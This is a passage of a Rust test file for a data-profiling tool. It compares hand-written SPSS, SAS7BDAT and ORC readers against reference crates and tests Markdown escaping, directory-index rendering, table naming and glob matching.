    );
}

/// Both readers must agree on success/failure for genuinely bad
/// input - real-fixture comparisons are the assertion above; this
/// one covers `malformed_garbage.sas7bdat` separately since a clean
/// rejection has no field-by-field output to compare.
#[cfg(feature = "sas7bdat")]
#[test]
fn sas7bdat_reader_agrees_with_the_sas7bdat_crate_on_malformed_input() {
    let path = Path::new("tests/fixtures/malformed_garbage.sas7bdat");
    let mine = sas7bdat_support::columns_from_sas7bdat(path, None, 100);
    let theirs = columns_from_sas7bdat_via_sas7bdat_crate(path, None, 100);
    assert_eq!(mine.is_ok(), theirs.is_ok());
}

/// Test-only: `ambers` is a dev-dependency that was never a runtime
/// dependency of this project's own `spss` feature to begin with (see
/// Cargo.toml) - `spss_support`'s own hand-rolled reader was built and
/// verified directly against `ambers`'s own source from the start.
/// This function's only job is producing the "expected" side of
/// `spss_reader_matches_the_ambers_crate_output_exactly` by reading the
/// same file through `ambers`'s real, independent Arrow-based decoder
/// and reducing its `RecordBatch` to the same `ColumnProfile` shape
/// this project's own reader produces, via the same shared
/// `array_value_to_string`/`profile_column` machinery this project's
/// Parquet/Arrow IPC oracles already lean on for exactly this reason.
#[cfg(all(test, feature = "spss"))]
fn columns_from_spss_via_ambers_crate(path: &Path, n_samples: usize) -> Result<Vec<ColumnProfile>> {
    use ambers::MissingSpec;
    use arrow57::array::Float64Array;
    use arrow57::datatypes::DataType;

    let (batch, meta) =
        ambers::read_sav(path).map_err(|e| Error::from(std::io::Error::other(e.to_string())))?;
    let schema = batch.schema();

    let mut columns = Vec::with_capacity(schema.fields().len());
    for (i, field) in schema.fields().iter().enumerate() {
        let array = batch.column(i);
        let is_numeric = matches!(
            field.data_type(),
            DataType::Float64 | DataType::Date32 | DataType::Timestamp(..) | DataType::Duration(..)
        );
        let current_type = if is_numeric { "f64" } else { "String" };
        // `ambers`'s own `RecordBatch` only ever nulls out SYSMIS - a
        // *user-declared* missing value (e.g. "999 means Refused",
        // this project's own `edge_spss_missing_values.sav` fixture)
        // stays a genuine, present value in the batch, with the
        // declaration surfaced separately in `meta.
        // variable_missing_values` instead (a real, independent-
        // library design choice, not a defect - "missing" here is a
        // domain decision a caller opts into, not a data-integrity
        // one). This project's own reader excludes both, so the
        // oracle applies the same declared-missing filtering here to
        // keep the comparison apples-to-apples rather than either
        // loosening this project's own reader or weakening the
        // assertion.
        let specs: Vec<MissingSpec> = meta
            .variable_missing_values
            .get(field.name())
            .cloned()
            .unwrap_or_default();
        let total = array.len();
        let mut raw_values = Vec::with_capacity(total);
        // Arrow's own `Display` for a plain `Float64` always keeps a
        // decimal point (`"1.0"`), unlike this project's own
        // established convention (a whole-number-valued f64 renders
        // without a trailing ".0", the same as dBase/Stata/SAS7BDAT's
        // readers already do) - normalized here, in the oracle's own
        // wrapper, rather than changing this project's reader to match
        // an oracle-specific formatting quirk it doesn't otherwise
        // need to (the same "don't trust the oracle's own rendering
        // verbatim" treatment this project's Parquet Float16 oracle
        // comparison already needed for an analogous reason).
        let plain_floats = array.as_any().downcast_ref::<Float64Array>();
        for row in 0..total {
            if array.is_null(row) {
                continue;
            }
            if let Some(floats) = plain_floats {
                let v = floats.value(row);
                let excluded = specs.iter().any(|spec| match spec {
                    MissingSpec::Value(mv) => *mv == v,
                    MissingSpec::Range { lo, hi } => v >= *lo && v <= *hi,
                    MissingSpec::StringValue(_) => false,
                });
                if excluded {
                    continue;
                }
                raw_values.push(if v.fract() == 0.0 && v.abs() < 1e15 {
                    format!("{v:.0}")
                } else {
                    v.to_string()
                });
            } else {
                let s = arrow57::util::display::array_value_to_string(array, row)
                    .context("ambers oracle: failed to stringify a cell")?;
                let excluded = specs.iter().any(|spec| {
                        matches!(spec, MissingSpec::StringValue(sv) if sv.trim_end() == s.trim_end())
                    });
                if excluded {
                    continue;
                }
                raw_values.push(s);
            }
        }
        columns.push(profile_column(
            ColumnInput {
                name: field.name().clone(),
                current_type: current_type.to_string(),
                raw_values,
                total,
                skip_heuristics: false,
            },
            n_samples,
        ));
    }
    Ok(columns)
}

/// Cross-verification oracle for the hand-rolled SPSS reader
/// (`spss_support` - see Cargo.toml) against the real `ambers` crate,
/// kept as a dev-only dependency for exactly this purpose. Compares
/// column names, the numeric/string current-type split, and
/// `sample_values` (not full `raw_values`) - `ambers` resolves a
/// native SPSS date to Arrow's own `Date32` and a datetime to a
/// microsecond `Timestamp`, and while both readers agree on the
/// resulting calendar date/time (confirmed directly - Arrow's own
/// `Display` for both types already renders the same ISO shape this
/// project's own `EpochDate`/`EpochDateTime` formatters produce), a
/// looser `sample_values`-only comparison keeps this test from being
/// needlessly brittle against a future rendering-convention change in
/// either crate for a value this project never claims byte-identical
/// formatting on in the first place (e.g. `ideal_type`'s own
/// downstream type inference, not raw string equality, is what this
/// project actually guarantees for a date column - see the design
/// philosophy section in docs/history).
/// Variable labels become `description` and value labels a note,
/// checked against `ambers`' own `SpssMetadata` on every fixture that
/// has any and on the ones that have none - which must stay empty.
#[cfg(feature = "spss")]
#[test]
fn spss_labels_match_the_ambers_crate() {
    let mut labelled = 0;
    for f in [
        "tests/fixtures/edge_spss_labels.sav",
        "tests/fixtures/edge_spss_labels_compressed.zsav",
        "tests/fixtures/type_detection.sav",
        "tests/fixtures/edge_spss_missing_values.sav",
        "tests/fixtures/edge_spss_very_long_string.sav",
    ] {
        let path = Path::new(f);
        let mine = spss_support::columns_from_spss(path, None, 3).unwrap();
        let (_, meta) = ambers::read_sav(path).unwrap();
        for col in &mine {
            let label = meta
                .variable_labels
                .get(&col.name)
                .cloned()
                .unwrap_or_default();
            assert_eq!(col.description, label, "{f} col '{}': label", col.name);
            let pairs: Vec<(String, String)> = meta
                .variable_value_labels
                .get(&col.name)
                .map(|m| m.iter().map(|(v, t)| (v.to_string(), t.clone())).collect())
                .unwrap_or_default();
            let mut expected = ColumnProfile::default();
            apply_variable_labels(&mut expected, "", &pairs);
            if expected.notes.is_empty() {
                assert!(
                    !col.notes.contains("value labels"),
                    "{f} col '{}'",
                    col.name
                );
            } else {
                assert!(
                    col.notes.contains(&expected.notes),
                    "{f} col '{}': {:?} lacks {:?}",
                    col.name,
                    col.notes,
                    expected.notes
                );
                labelled += 1;
            }
        }
    }
    assert!(labelled >= 6, "expected labelled columns, saw {labelled}");
}

#[cfg(feature = "spss")]
#[test]
fn spss_reader_matches_the_ambers_crate_output_exactly() {
    for f in [
        "tests/fixtures/type_detection.sav",
        "tests/fixtures/edge_spss_missing_values.sav",
        "tests/fixtures/edge_spss_very_long_string.sav",
        "tests/fixtures/edge_spss_bytecode_compressed.sav",
        "tests/fixtures/edge_spss_uncompressed_equivalent.sav",
        "tests/fixtures/edge_spss_zlib_compressed.zsav",
    ] {
        let path = Path::new(f);
        let mine = spss_support::columns_from_spss(path, None, 100)
            .unwrap_or_else(|e| panic!("{f}: hand-rolled reader failed: {e:?}"));
        let theirs = columns_from_spss_via_ambers_crate(path, 100)
            .unwrap_or_else(|e| panic!("{f}: ambers-crate-based oracle failed: {e:?}"));

        assert_eq!(
            mine.iter().map(|c| &c.name).collect::<Vec<_>>(),
            theirs.iter().map(|c| &c.name).collect::<Vec<_>>(),
            "{f}: column names differ"
        );
        for (m, t) in mine.iter().zip(theirs.iter()) {
            assert_eq!(
                m.current_type, t.current_type,
                "{f} col '{}': current_type",
                m.name
            );
            assert_eq!(
                m.missing_pct, t.missing_pct,
                "{f} col '{}': missing_pct",
                m.name
            );
            assert_eq!(
                m.sample_values, t.sample_values,
                "{f} col '{}': sample_values",
                m.name
            );
        }
    }
}

/// Both readers must agree on success/failure for genuinely bad
/// input - real-fixture comparisons are the assertion above; this one
/// covers `malformed_garbage.sav` separately since a clean rejection
/// has no field-by-field output to compare.
#[cfg(feature = "spss")]
#[test]
fn spss_reader_agrees_with_the_ambers_crate_on_malformed_input() {
    let path = Path::new("tests/fixtures/malformed_garbage.sav");
    let mine = spss_support::columns_from_spss(path, None, 100);
    let theirs = columns_from_spss_via_ambers_crate(path, 100);
    assert_eq!(mine.is_ok(), theirs.is_ok());
}

/// Test-only: `orc-rust` is a dev-dependency that was never a runtime
/// dependency of this project's own `orc` feature to begin with (see
/// Cargo.toml) - `orc_support`'s own hand-rolled reader was built and
/// verified directly against `orc-rust`'s own source (plus the
/// official `apache/orc-format` specification) from the start, the
/// same "went straight to a hand-roll, never shipped the real crate
/// first" story SPSS/`ambers` already tell. This function's only job
/// is producing the "expected" side of
/// `orc_reader_matches_the_orc_rust_crate_output_exactly` by reading
/// the same file through `orc-rust`'s real, independent Arrow-based
/// decoder.
#[cfg(all(test, feature = "orc"))]
fn columns_from_orc_via_orc_rust_crate(
    path: &Path,
    n_samples: usize,
) -> Result<Vec<ColumnProfile>> {
    use arrow58::array::Float32Array;
    use arrow58::array::Float64Array;
    use arrow58::datatypes::DataType;

    let file = std::fs::File::open(path).context("failed to open ORC fixture")?;
    let builder = orc_rust::ArrowReaderBuilder::try_new(file)
        .map_err(|e| Error::from(std::io::Error::other(e.to_string())))?;
    let schema = builder.schema();
    let reader = builder.build();

    let n = schema.fields().len();
    let mut current_types: Vec<&'static str> = Vec::with_capacity(n);
    for field in schema.fields() {
        let t = match field.data_type() {
            DataType::Boolean => "bool",
            DataType::Int8 | DataType::Int16 | DataType::Int32 | DataType::Int64 => "i64",
            DataType::Float32 | DataType::Float64 => "f64",
            DataType::Utf8 | DataType::Binary => "String",
            DataType::Decimal128(..) => "Decimal",
            DataType::Date32 => "Date",
            DataType::Timestamp(..) => "Timestamp",
            other => bail!("orc-rust oracle: unhandled Arrow data type {other:?}"),
        };
        current_types.push(t);
    }
    let mut raw_values: Vec<Vec<String>> = vec![Vec::new(); n];
    let mut total = 0usize;

    for batch in reader {
        let batch = batch.map_err(|e| Error::from(std::io::Error::other(e.to_string())))?;
        total += batch.num_rows();
        #[allow(clippy::needless_range_loop)]
        for i in 0..n {
            let array = batch.column(i);
            let plain_f64 = array.as_any().downcast_ref::<Float64Array>();
            let plain_f32 = array.as_any().downcast_ref::<Float32Array>();
            for row in 0..array.len() {
                if array.is_null(row) {
                    continue;
                }
                // Arrow's own `Display` for a plain float always
                // keeps a trailing decimal point (`"1.0"`), unlike
                // this project's own established convention - the
                // same oracle-specific quirk the SPSS/`ambers` oracle
                // above already had to normalize away, for the
                // identical reason.
                let s = if let Some(floats) = plain_f64 {
                    let v = floats.value(row);
                    if v.fract() == 0.0 && v.abs() < 1e15 {
                        format!("{v:.0}")
                    } else {
                        v.to_string()
                    }
                } else if let Some(floats) = plain_f32 {
                    let v = floats.value(row);
                    if v.fract() == 0.0 && v.abs() < 1e7 {
                        format!("{v:.0}")
                    } else {
                        v.to_string()
                    }
                } else if matches!(array.data_type(), DataType::Binary) {
                    let bin = array
                        .as_any()
                        .downcast_ref::<arrow58::array::BinaryArray>()
                        .context("orc-rust oracle: expected a BinaryArray")?;
                    bin.value(row).iter().map(|b| format!("{b:02x}")).collect()
                } else if let Some(ts) = array
                    .as_any()
                    .downcast_ref::<arrow58::array::TimestampNanosecondArray>()
                {
                    // Arrow's own `Display` for a timestamp trims
                    // trailing-zero fractional digits (and omits the
                    // fraction entirely for an exact whole second),
                    // unlike this project's own fixed 9-digit
                    // nanosecond rendering - both represent the
                    // identical instant, so this re-derives the
                    // string through this project's own formatter
                    // for an apples-to-apples comparison, the same
                    // "don't trust the oracle's own rendering
                    // verbatim" treatment every other oracle in this
                    // file already needs somewhere.
                    let nanos_since_epoch = ts.value(row);
                    EpochDateTime::from_unix_seconds(
                        nanos_since_epoch.div_euclid(1_000_000_000),
                        nanos_since_epoch.rem_euclid(1_000_000_000) as u32,
                    )
                    .map(|dt| dt.format_t_frac(9))
                    .context("orc-rust oracle: timestamp out of representable range")?
                } else {
                    arrow58::util::display::array_value_to_string(array, row)
                        .context("orc-rust oracle: failed to stringify a cell")?
                };
                raw_values[i].push(s);
            }
        }
    }

    let mut columns = Vec::with_capacity(n);
    for (i, field) in schema.fields().iter().enumerate() {
        columns.push(profile_column(
            ColumnInput {
                name: field.name().clone(),
                current_type: current_types[i].to_string(),
                raw_values: std::mem::take(&mut raw_values[i]),
                total,
                skip_heuristics: false,
            },
            n_samples,
        ));
    }
    Ok(columns)
}

/// Cross-verification oracle for the hand-rolled ORC reader
/// (`orc_support` - see Cargo.toml) against the real `orc-rust`
/// crate, kept as a dev-only dependency for exactly this purpose.
#[cfg(feature = "orc")]
#[test]
fn orc_reader_matches_the_orc_rust_crate_output_exactly() {
    for f in [
        "tests/fixtures/type_detection.orc",
        "tests/fixtures/edge_orc_rle_v2_encodings.orc",
        "tests/fixtures/edge_orc_missing_values.orc",
        "tests/fixtures/edge_orc_dictionary_strings.orc",
        "tests/fixtures/edge_orc_binary_and_bool.orc",
        "tests/fixtures/edge_orc_compression_none.orc",
        "tests/fixtures/edge_orc_compression_zlib.orc",
        "tests/fixtures/edge_orc_compression_snappy.orc",
        "tests/fixtures/edge_orc_compression_zstd.orc",
        "tests/fixtures/edge_orc_compression_lz4.orc",
        "tests/fixtures/edge_orc_decimal_and_timestamp.orc",
    ] {
        let path = Path::new(f);
        let mine = orc_support::columns_from_orc(path, None, 100)
            .unwrap_or_else(|e| panic!("{f}: hand-rolled reader failed: {e:?}"));
        let theirs = columns_from_orc_via_orc_rust_crate(path, 100)
            .unwrap_or_else(|e| panic!("{f}: orc-rust-crate-based oracle failed: {e:?}"));

        assert_eq!(
            mine.iter().map(|c| &c.name).collect::<Vec<_>>(),
            theirs.iter().map(|c| &c.name).collect::<Vec<_>>(),
            "{f}: column names differ"
        );
        for (m, t) in mine.iter().zip(theirs.iter()) {
            assert_eq!(
                m.current_type, t.current_type,
                "{f} col '{}': current_type",
                m.name
            );
            assert_eq!(
                m.missing_pct, t.missing_pct,
                "{f} col '{}': missing_pct",
                m.name
            );
            assert_eq!(
                m.sample_values, t.sample_values,
                "{f} col '{}': sample_values",
                m.name
            );
        }
    }
}

/// Both readers must agree on success/failure for genuinely bad
/// input - real-fixture comparisons are the assertion above; this one
/// covers `malformed_garbage.orc` separately since a clean rejection
/// has no field-by-field output to compare.
#[cfg(feature = "orc")]
#[test]
fn orc_reader_agrees_with_the_orc_rust_crate_on_malformed_input() {
    let path = Path::new("tests/fixtures/malformed_garbage.orc");
    let mine = orc_support::columns_from_orc(path, None, 100);
    let theirs = columns_from_orc_via_orc_rust_crate(path, 100);
    assert_eq!(mine.is_ok(), theirs.is_ok());
}

// --- Markdown rendering helpers ---

#[test]
fn md_code_span_wraps_plain_content_in_a_single_backtick_pair() {
    assert_eq!(md_code_span("hello"), "`hello`");
    assert_eq!(md_code_span("a|b"), "`a|b`");
}

#[test]
fn md_code_span_widens_its_fence_past_the_longest_internal_backtick_run() {
    // One internal backtick needs a two-backtick fence, or the span
    // would close on the first internal backtick instead of wrapping it.
    assert_eq!(md_code_span("a`b"), "``a`b``");
    // Two consecutive internal backticks need a three-backtick fence.
    assert_eq!(md_code_span("a``b"), "```a``b```");
}

#[test]
fn md_code_span_pads_content_that_starts_or_ends_with_a_backtick() {
    assert_eq!(md_code_span("`x"), "`` `x ``");
    assert_eq!(md_code_span("x`"), "`` x` ``");
    assert_eq!(md_code_span(""), "`  `");
}

#[test]
fn clean_sample_value_for_markdown_leaves_a_short_value_untouched() {
    assert_eq!(clean_sample_value_for_markdown("550e8400"), "550e8400");
}

#[test]
fn clean_sample_value_for_markdown_truncates_by_char_not_byte_count() {
    // 61 multi-byte characters (café repeated) - a byte-offset slice at
    // MAX_SAMPLE_VALUE_CHARS would either panic or cut mid-character;
    // this must stop at exactly 60 real characters plus the ellipsis.
    let long_value: String = "café".repeat(20); // 80 chars, each up to 2 bytes
    let cleaned = clean_sample_value_for_markdown(&long_value);
    assert_eq!(cleaned.chars().count(), MAX_SAMPLE_VALUE_CHARS + 1); // +1 for '…'
    assert!(cleaned.ends_with('…'));
    assert!(long_value.starts_with(cleaned.trim_end_matches('…')));
}

#[test]
fn clean_sample_value_for_markdown_replaces_embedded_newlines_with_spaces() {
    assert_eq!(
        clean_sample_value_for_markdown("line1\nline2"),
        "line1 line2"
    );
}

#[test]
fn clean_sample_value_for_markdown_escapes_pipes_even_though_the_caller_wraps_it_in_a_code_span() {
    // Locks in the exact shape of the GFM spec's own worked example
    // (example 200: `` b `\|` az `` renders as `b <code>|</code> az`)
    // - a code span does not protect a literal `|` from being read as
    // a table-cell delimiter, since row-splitting happens on the raw
    // source text before any inline content is parsed.
    assert_eq!(clean_sample_value_for_markdown("a|b"), "a\\|b");
}

#[test]
fn render_sample_values_cell_code_spans_each_value_separately() {
    let values = vec![
        "40.7128,-74.0060".to_string(),
        "51.5074,-0.1278".to_string(),
    ];
    assert_eq!(
        render_sample_values_cell(&values),
        "`40.7128,-74.0060`, `51.5074,-0.1278`"
    );
}

#[test]
fn render_sample_values_cell_is_empty_for_no_samples() {
    assert_eq!(render_sample_values_cell(&[]), "");
}

#[test]
fn render_sample_values_cell_escapes_a_pipe_inside_the_code_span() {
    let values = vec!["shell | pipe".to_string()];
    assert_eq!(render_sample_values_cell(&values), "`shell \\| pipe`");
}

#[test]
fn md_anchor_slug_is_unique_across_two_tables_that_slugify_identically() {
    // "Order Details" and "order-details" collapse to the same base
    // slug once lowercased and punctuation-folded - the trailing index
    // is what actually guarantees uniqueness, not the name itself.
    assert_ne!(
        md_anchor_slug("Order Details", 0),
        md_anchor_slug("order-details", 1)
    );
}

#[test]
fn render_markdown_caps_the_table_of_contents_past_max_toc_entries() {
    let tables: BTreeMap<String, Vec<ColumnProfile>> = (0..MAX_TOC_ENTRIES + 5)
        .map(|i| (format!("t{i:03}"), Vec::new()))
        .collect();
    let md = render_markdown("many.ini", &InputFormat::Ini, &tables);
    assert_eq!(md.matches("](#t").count(), MAX_TOC_ENTRIES);
    assert!(md.contains("…and 5 more table(s)"));
    // Every table still gets its own real anchor and heading, even the
    // ones the capped ToC listing above doesn't link to.
    assert_eq!(md.matches("<a id=\"t").count(), MAX_TOC_ENTRIES + 5);
}

#[test]
fn render_markdown_bolds_missing_pct_at_or_above_the_high_threshold() {
    let profile_at = |missing_pct: f64| ColumnProfile {
        name: "col".to_string(),
        current_type: "String".to_string(),
        ideal_type: "String".to_string(),
        description: String::new(),
        missing_pct,
        sample_values: vec![],
        notes: String::new(),
        row_count: 10,
        numeric_stats: None,
        content: None,
        references: Vec::new(),
        value_sketch: None,
        temporal_format: None,
    };
    let tables: BTreeMap<String, Vec<ColumnProfile>> = std::iter::once((
        "t".to_string(),
        vec![
            profile_at(HIGH_MISSING_PCT_THRESHOLD - 0.1),
            profile_at(HIGH_MISSING_PCT_THRESHOLD),
        ],
    ))
    .collect();
    let md = render_markdown("f.csv", &InputFormat::Csv, &tables);
    assert!(md.contains(&format!("{:.1}%", HIGH_MISSING_PCT_THRESHOLD - 0.1)));
    assert!(!md.contains(&format!("**{:.1}%**", HIGH_MISSING_PCT_THRESHOLD - 0.1)));
    assert!(md.contains(&format!("**{:.1}%**", HIGH_MISSING_PCT_THRESHOLD)));
}

// --- escape_md hardening ---

#[test]
fn escape_md_leaves_snake_case_names_untouched() {
    // Every underscore here is intraword (alphanumeric on both
    // sides) - CommonMark itself never treats these as emphasis, so
    // escaping them would only add visual noise to the overwhelmingly
    // common case in this tool's own domain.
    assert_eq!(escape_md("user_uuid"), "user_uuid");
    assert_eq!(escape_md("a_b_c_d"), "a_b_c_d");
}

#[test]
fn escape_md_escapes_a_leading_and_trailing_underscore() {
    // Neither underscore here is intraword (each has a non-
    // alphanumeric neighbor - the string boundary itself) - left
    // unescaped, "_bold_" would render as emphasis around "bold".
    assert_eq!(escape_md("_bold_"), "\\_bold\\_");
}

#[test]
fn escape_md_neutralizes_raw_html_and_emphasis_markup() {
    assert_eq!(
        escape_md("<script>alert(1)</script>"),
        "\\<script>alert(1)\\</script>"
    );
    assert_eq!(escape_md("a*b"), "a\\*b");
    assert_eq!(escape_md("a`b"), "a\\`b");
    assert_eq!(escape_md("a[b]c"), "a\\[b\\]c");
    assert_eq!(escape_md("a~~b~~c"), "a\\~\\~b\\~\\~c");
}

#[test]
fn escape_md_does_not_double_escape_a_backslash_next_to_a_special_char() {
    // A single pass, not sequential `.replace()` calls, is what makes
    // this come out right: escaping `*` before `\` (or vice versa) in
    // two separate passes would re-match and doubly-escape whichever
    // backslash was inserted first.
    assert_eq!(escape_md("a\\*b"), "a\\\\\\*b");
}

#[test]
fn escape_md_still_borrows_when_nothing_needs_escaping() {
    assert!(matches!(escape_md("plain text"), Cow::Borrowed(_)));
}

// --- row_count / "Rows:" caption ---

#[test]
fn render_markdown_shows_a_row_count_for_a_single_table_source() {
    let profile = ColumnProfile {
        name: "id".to_string(),
        current_type: "i64".to_string(),
        ideal_type: "i64".to_string(),
        description: String::new(),
        missing_pct: 0.0,
        sample_values: vec!["1".to_string()],
        notes: String::new(),
        row_count: 42,
        numeric_stats: None,
        content: None,
        references: Vec::new(),
        value_sketch: None,
        temporal_format: None,
    };
    let tables: BTreeMap<String, Vec<ColumnProfile>> =
        std::iter::once(("t".to_string(), vec![profile])).collect();
    let md = render_markdown("f.csv", &InputFormat::Csv, &tables);
    assert!(md.contains("**Rows:** 42"));
}

#[test]
fn render_markdown_shows_a_per_table_row_count_for_multi_table_sources() {
    let profile_with_rows = |row_count: usize| ColumnProfile {
        name: "id".to_string(),
        current_type: "i64".to_string(),
        ideal_type: "i64".to_string(),
        description: String::new(),
        missing_pct: 0.0,
        sample_values: vec![],
        notes: String::new(),
        row_count,
        numeric_stats: None,
        content: None,
        references: Vec::new(),
        value_sketch: None,
        temporal_format: None,
    };
    let tables: BTreeMap<String, Vec<ColumnProfile>> = [
        ("events".to_string(), vec![profile_with_rows(3)]),
        ("users".to_string(), vec![profile_with_rows(7)]),
    ]
    .into_iter()
    .collect();
    let md = render_markdown("f.sqlite", &InputFormat::Sqlite, &tables);
    // The top summary line never claims one aggregate row count across
    // multiple, independently-sized tables.
    assert!(!md.contains("· **Rows:**"));
    assert!(md.contains("**Rows:** 3"));
    assert!(md.contains("**Rows:** 7"));
}

// --- Directory-batch mode's top-level index ---

#[test]
fn md_link_dest_wraps_a_plain_path_in_angle_brackets() {
    assert_eq!(
        md_link_dest("data.csv.dictionary.md"),
        "<data.csv.dictionary.md>"
    );
}

#[test]
fn md_link_dest_escapes_angle_brackets_and_backslashes() {
    assert_eq!(md_link_dest("a<b>c\\d"), "<a\\<b\\>c\\\\d>");
}

#[test]
fn relative_display_path_joins_nested_components_with_forward_slashes() {
    let root = Path::new("/tmp/batch");
    let path = Path::new("/tmp/batch/level1/level2/deep.csv");
    assert_eq!(relative_display_path(root, path), "level1/level2/deep.csv");
}

#[test]
fn relative_display_path_handles_a_top_level_file() {
    let root = Path::new("/tmp/batch");
    let path = Path::new("/tmp/batch/top.csv");
    assert_eq!(relative_display_path(root, path), "top.csv");
}

#[test]
fn looks_like_own_loaded_database_recognizes_the_double_extension_shape() {
    // The exact shape directory-mode --load-into's own per-file
    // naming always produces (<original-filename>.sqlite/.duckdb) -
    // the stem left over once the sqlite/duckdb extension is
    // stripped still carries a real extension of its own.
    assert!(looks_like_own_loaded_database(Path::new(
        "sample.csv.sqlite"
    )));
    assert!(looks_like_own_loaded_database(Path::new(
        "data.yaml.duckdb"
    )));
    assert!(looks_like_own_loaded_database(Path::new(
        "sub/nested.json.sqlite"
    )));
}

#[test]
fn looks_like_own_loaded_database_does_not_flag_a_genuine_single_extension_database() {
    // A real, unrelated SQLite/DuckDB database someone already had -
    // no double extension, so this must stay real, legitimate input
    // for sniff-rs to keep profiling normally, not something to
    // silently skip.
    assert!(!looks_like_own_loaded_database(Path::new(
        "warehouse.sqlite"
    )));
    assert!(!looks_like_own_loaded_database(Path::new(
        "analytics.duckdb"
    )));
}

#[test]
fn looks_like_own_loaded_database_ignores_every_other_extension() {
    assert!(!looks_like_own_loaded_database(Path::new("sample.csv")));
    assert!(!looks_like_own_loaded_database(Path::new("sample.csv.sql")));
    assert!(!looks_like_own_loaded_database(Path::new("no_extension")));
}

#[test]
fn combine_qualifier_from_path_sanitizes_separators_and_strips_the_extension() {
    assert_eq!(combine_qualifier_from_path("2024/sales.csv"), "2024_sales");
    assert_eq!(combine_qualifier_from_path("sales.csv"), "sales");
    assert_eq!(
        combine_qualifier_from_path("data files/my report (v2).xlsx"),
        "data_files_my_report_v2"
    );
}

#[test]
fn combine_qualifier_from_path_only_treats_a_dot_in_the_final_component_as_the_extension() {
    // A '.' inside an earlier directory name must never be mistaken
    // for the file's own extension boundary.
    assert_eq!(combine_qualifier_from_path("a.b/sales.csv"), "a_b_sales");
}

#[test]
fn combine_qualifier_from_path_falls_back_when_sanitizing_leaves_nothing() {
    assert_eq!(combine_qualifier_from_path("..."), "file");
}

#[test]
fn combined_table_namer_always_prefixes_with_the_qualifier_never_only_on_collision() {
    // Settled directly with the user: a table's own combined name is
    // always <qualifier>__<real name>, even when nothing else in the
    // run would actually collide with a plain, unqualified name.
    let mut namer = CombinedTableNamer::new();
    assert_eq!(namer.resolve("sales", "sales"), "sales__sales");
    assert_eq!(namer.resolve("2024_sales", "sales"), "2024_sales__sales");
}

#[test]
fn combined_table_namer_disambiguates_a_genuine_qualifier_collision() {
    // Two different relative paths ("a/b.csv" and "a_b.csv") sanitize
    // to the identical qualifier ("a_b") - the numbered-suffix safety
    // net must still keep their own combined names apart.
    let mut namer = CombinedTableNamer::new();
    let first = namer.resolve(&combine_qualifier_from_path("a/b.csv"), "b");
    let second = namer.resolve(&combine_qualifier_from_path("a_b.csv"), "b");
    assert_ne!(first, second);
    assert_eq!(first, "a_b__b");
    assert_eq!(second, "a_b__b_2");
}

fn index_entry(source: &str, output: &str, tables: usize, cols: usize) -> BatchIndexEntry {
    BatchIndexEntry {
        source_relative: source.to_string(),
        output_relative: output.to_string(),
        table_count: tables,
        col_count: cols,
    }
}

#[test]
fn render_directory_index_lists_files_and_omits_the_skipped_section_when_empty() {
    let entries = vec![
        index_entry("a.csv", "a.csv.dictionary.md", 1, 3),
        index_entry("sub/b.jsonl", "sub/b.jsonl.dictionary.md", 1, 5),
    ];
    let md = render_directory_index(Path::new("/tmp/data"), &entries, &[], &[], &[], 2, 8);
    assert!(md.contains("**Files:** 2 · **Tables:** 2 · **Columns:** 8"));
    assert!(!md.contains("**Skipped:**"));
    assert!(md.contains("| a.csv | 1 | 3 | [a.csv.dictionary.md](<a.csv.dictionary.md>) |"));
    assert!(!md.contains("## Skipped"));
}

#[test]
fn render_directory_index_lists_unrecognized_files_under_a_skipped_section() {
    let entries = vec![index_entry("a.csv", "a.csv.dictionary.md", 1, 3)];
    let unrecognized = vec!["README.txt".to_string(), "notes.log".to_string()];
    let md = render_directory_index(
        Path::new("/tmp/data"),
        &entries,
        &unrecognized,
        &[],
        &[],
        1,
        3,
    );
    assert!(md.contains("**Skipped:** 2"));
    assert!(md.contains("## Skipped"));
    assert!(md.contains("- README.txt - unrecognized format"));
    assert!(md.contains("- notes.log - unrecognized format"));
}

#[test]
fn render_directory_index_caps_the_files_table_past_max_toc_entries() {
    let entries: Vec<BatchIndexEntry> = (0..MAX_TOC_ENTRIES + 7)
        .map(|i| {
            index_entry(
                &format!("f{i:03}.csv"),
                &format!("f{i:03}.csv.dictionary.md"),
                1,
                1,
            )
        })
        .collect();
    let md = render_directory_index(
        Path::new("/tmp/data"),
        &entries,
        &[],
        &[],
        &[],
        entries.len(),
        entries.len(),
    );
    assert_eq!(md.matches("| f").count(), MAX_TOC_ENTRIES);
    assert!(md.contains("…and 7 more file(s) not shown here"));
}

fn batch_failure(file: &str, error: &str) -> BatchFailure {
    BatchFailure {
        source_relative: file.to_string(),
        error: error.to_string(),
    }
}

#[test]
fn render_directory_index_lists_failed_files_with_their_errors() {
    let entries = vec![index_entry("a.csv", "a.csv.dictionary.md", 1, 3)];
    let failed = vec![batch_failure(
        "b.csv",
        "failed processing \"b.csv\"\n\nCaused by:\n    0: CSV error: ragged row",
    )];
    let md = render_directory_index(Path::new("/tmp/data"), &entries, &[], &[], &failed, 1, 3);
    assert!(md.contains("**Failed:** 1"));
    assert!(md.contains("## Failed"));
    // Multi-line chains render on one table row (a raw newline would
    // corrupt the Markdown table), with the filename intact.
    assert!(md.contains("| b.csv | failed processing"));
    assert!(md.contains("Caused by:"));
    assert!(!md.contains("## Empty"));
}

#[test]
fn render_directory_index_lists_empty_files_separately_from_failures() {
    let entries = vec![index_entry("a.csv", "a.csv.dictionary.md", 1, 3)];
    let empty = vec!["blank.xlsx".to_string()];
    let md = render_directory_index(Path::new("/tmp/data"), &entries, &[], &empty, &[], 1, 3);
    assert!(md.contains("## Empty"));
    assert!(md.contains("- blank.xlsx - no tables to profile"));
    assert!(!md.contains("## Failed"));
}

#[test]
fn render_directory_index_json_carries_failed_and_empty_arrays() {
    let entries = vec![index_entry("a.csv", "a.csv.dictionary.md", 1, 3)];
    let failed = vec![batch_failure("b.csv", "boom")];
    let empty = vec!["blank.xlsx".to_string()];
    let parsed: serde_json::Value = serde_json::from_str(&render_directory_index_json(
        Path::new("/tmp/data"),
        &entries,
        &[],
        &empty,
        &failed,
        1,
        3,
    ))
    .expect("index JSON must parse via the real serde_json oracle");
    assert_eq!(parsed["failed"][0]["file"], "b.csv");
    assert_eq!(parsed["failed"][0]["error"], "boom");
    assert_eq!(parsed["empty"][0], "blank.xlsx");
}

#[test]
fn glob_match_star_question_and_star_star() {
    // `*` spans anything but `/`.
    assert!(glob_match("*.csv", "a.csv"));
    assert!(!glob_match("*.csv", "sub/a.csv"));
    assert!(glob_match("sub/*.csv", "sub/a.csv"));
    assert!(!glob_match("sub/*.csv", "sub/deep/a.csv"));
    // A trailing `*` also matches the empty remainder (not just a
    // literal tail) - `sub/*` must match `sub/a.csv`, not only
